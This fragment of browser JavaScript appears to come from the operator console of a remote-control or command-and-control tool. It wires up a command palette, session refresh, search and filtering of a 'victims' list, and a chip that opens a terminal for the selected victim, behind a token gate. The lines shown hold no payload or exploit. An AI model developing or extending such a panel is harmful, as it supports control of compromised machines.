  if ((e.ctrlKey || e.metaKey) && e.key.toLowerCase() === 'k') { e.preventDefault(); openPalette(); }
  if (e.key === 'Escape') closePalette();
});

/* ---------- misc ---------- */
$('#refreshBtn').addEventListener('click', refreshSessions);
$('#search').addEventListener('input', renderVictims);
$$('#filter button').forEach((b) => b.addEventListener('click', () => {
  $$('#filter button').forEach((x) => x.classList.remove('on'));
  b.classList.add('on'); filter = b.dataset.f; renderVictims();
}));
$('#victimChip').addEventListener('click', () => { if (selected) go('terminal'); });

function pretty(data) {
  if (typeof data !== 'string') return String(data);
  const trimmed = data.trim();
  if (!trimmed) return '(empty)';
  if ((trimmed.startsWith('[') || trimmed.startsWith('{')) && trimmed.length < 200000) {
    try { return JSON.stringify(JSON.parse(trimmed), null, 2); } catch (_) {}
  }
  return data;
}

/* ---------- boot ---------- */
if (TOKEN) {
  api('/api/auth').then(openConsole).catch(() => {
    $('#console').classList.add('hidden');
    $('#gate').classList.remove('hidden');
  });
} else {
  $('#console').classList.add('hidden');
  $('#gate').classList.remove('hidden');
}
